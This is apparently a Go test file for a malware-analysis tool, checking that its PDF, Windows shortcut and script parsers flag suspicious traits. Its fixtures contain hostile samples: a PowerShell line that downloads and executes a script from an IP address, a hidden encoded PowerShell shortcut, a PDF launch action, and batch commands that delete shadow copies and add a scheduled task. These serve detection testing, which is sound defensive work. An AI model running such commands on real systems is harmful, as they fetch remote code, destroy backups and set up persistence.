package filetype

import (
	"bytes"
	"encoding/binary"
	"testing"
	"unicode/utf16"

	"dissect/internal/model"
)

func TestParsePDFActiveContent(t *testing.T) {
	pdf := []byte("%PDF-1.7\n1 0 obj\n<< /Type /Page /OpenAction << /S /JavaScript /JS (app.alert(1)) >> /Launch (cmd.exe) /EmbeddedFile (x) >>\nendobj\n")
	rep := &model.Report{}
	if err := ParsePDF(pdf, rep); err != nil {
		t.Fatalf("ParsePDF: %v", err)
	}
	if rep.Format != model.FormatPDF {
		t.Fatalf("got format %s want PDF", rep.Format)
	}
	seen := map[string]bool{}
	for _, f := range rep.Findings {
		seen[f.ID] = true
	}
	for _, want := range []string{"pdf-launch-action", "pdf-javascript", "pdf-open-action", "pdf-embedded-file"} {
		if !seen[want] {
			t.Errorf("missing expected finding %q", want)
		}
	}
}

func makeSyntheticLNK(target, args, icon string) []byte {
	var buf bytes.Buffer
	hdr := make([]byte, 76)
	binary.LittleEndian.PutUint32(hdr[0:4], 0x4C)
	copy(hdr[4:20], lnkCLSID)
	flags := uint32(lnkHasLinkInfo | lnkHasArguments | lnkHasIconLocation | lnkIsUnicode)
	binary.LittleEndian.PutUint32(hdr[20:24], flags)
	buf.Write(hdr)

	// LinkInfo with LocalBasePath
	li := make([]byte, 28)
	binary.LittleEndian.PutUint32(li[0:4], uint32(28+len(target)+1))
	binary.LittleEndian.PutUint32(li[16:20], 28)
	buf.Write(li)
	buf.WriteString(target)
	buf.WriteByte(0)

	writeUStr := func(s string) {
		u := utf16.Encode([]rune(s))
		_ = binary.Write(&buf, binary.LittleEndian, uint16(len(u)))
		for _, c := range u {
			_ = binary.Write(&buf, binary.LittleEndian, c)
		}
	}
	writeUStr(args)
	writeUStr(icon)
	return buf.Bytes()
}

func TestParseLNKPhishing(t *testing.T) {
	data := makeSyntheticLNK(`C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`, `-w hidden -enc SQBFAFgA`, `C:\Windows\System32\shell32.dll`)
	rep := &model.Report{}
	if err := ParseLNK(data, rep); err != nil {
		t.Fatalf("ParseLNK: %v", err)
	}
	seen := map[string]bool{}
	for _, f := range rep.Findings {
		seen[f.ID] = true
	}
	for _, want := range []string{"lnk-lolbin-target", "lnk-suspicious-args", "lnk-icon-spoof"} {
		if !seen[want] {
			t.Errorf("missing expected finding %q (got %+v)", want, rep.Findings)
		}
	}
}

func TestParseScriptDetectionsAndBenign(t *testing.T) {
	// Malicious PowerShell
	mal := []byte("IEX (New-Object Net.WebClient).DownloadString('http://185.10.20.30/a.ps1') -w hidden\n$a = 'AmsiUtils'")
	label, ok := IsScript("drop.ps1", mal)
	if !ok {
		t.Fatal("expected drop.ps1 to be recognized as script")
	}
	rep := &model.Report{}
	if err := ParseScript("drop.ps1", mal, label, rep); err != nil {
		t.Fatalf("ParseScript: %v", err)
	}
	seen := map[string]bool{}
	for _, f := range rep.Findings {
		seen[f.ID] = true
	}
	for _, want := range []string{"scr-ps-iex", "scr-ps-download", "scr-ps-hidden", "scr-ps-amsi"} {
		if !seen[want] {
			t.Errorf("missing expected finding %q", want)
		}
	}

	// Benign script must trigger zero findings
	benign := []byte("Write-Output 'hello world'\nGet-Date\n")
	bRep := &model.Report{}
	if err := ParseScript("hello.ps1", benign, "PowerShell", bRep); err != nil {
		t.Fatalf("ParseScript benign: %v", err)
	}
	if len(bRep.Findings) != 0 {
		t.Errorf("expected 0 findings on benign ps1, got %+v", bRep.Findings)
	}

	// Batch ransomware indicator
	bat := []byte("@echo off\nvssadmin delete shadows /all /quiet\nschtasks /create /tn x /tr y\n")
	batRep := &model.Report{}
	if err := ParseScript("evil.bat", bat, "Batch Script", batRep); err != nil {
		t.Fatal(err)
	}
	bSeen := map[string]bool{}
	for _, f := range batRep.Findings {
		bSeen[f.ID] = true
	}
	if !bSeen["scr-shadow-del"] || !bSeen["scr-persist"] {
		t.Errorf("expected scr-shadow-del + scr-persist, got %+v", batRep.Findings)
	}
}

func FuzzParsePDF(f *testing.F) {
	f.Add([]byte("%PDF-1.7\n"))
	f.Fuzz(func(t *testing.T, data []byte) {
		_ = ParsePDF(data, &model.Report{})
	})
}

func FuzzParseLNK(f *testing.F) {
	f.Add(makeSyntheticLNK(`cmd.exe`, `/c whoami`, `icon.ico`))
	f.Fuzz(func(t *testing.T, data []byte) {
		_ = ParseLNK(data, &model.Report{})
	})
}
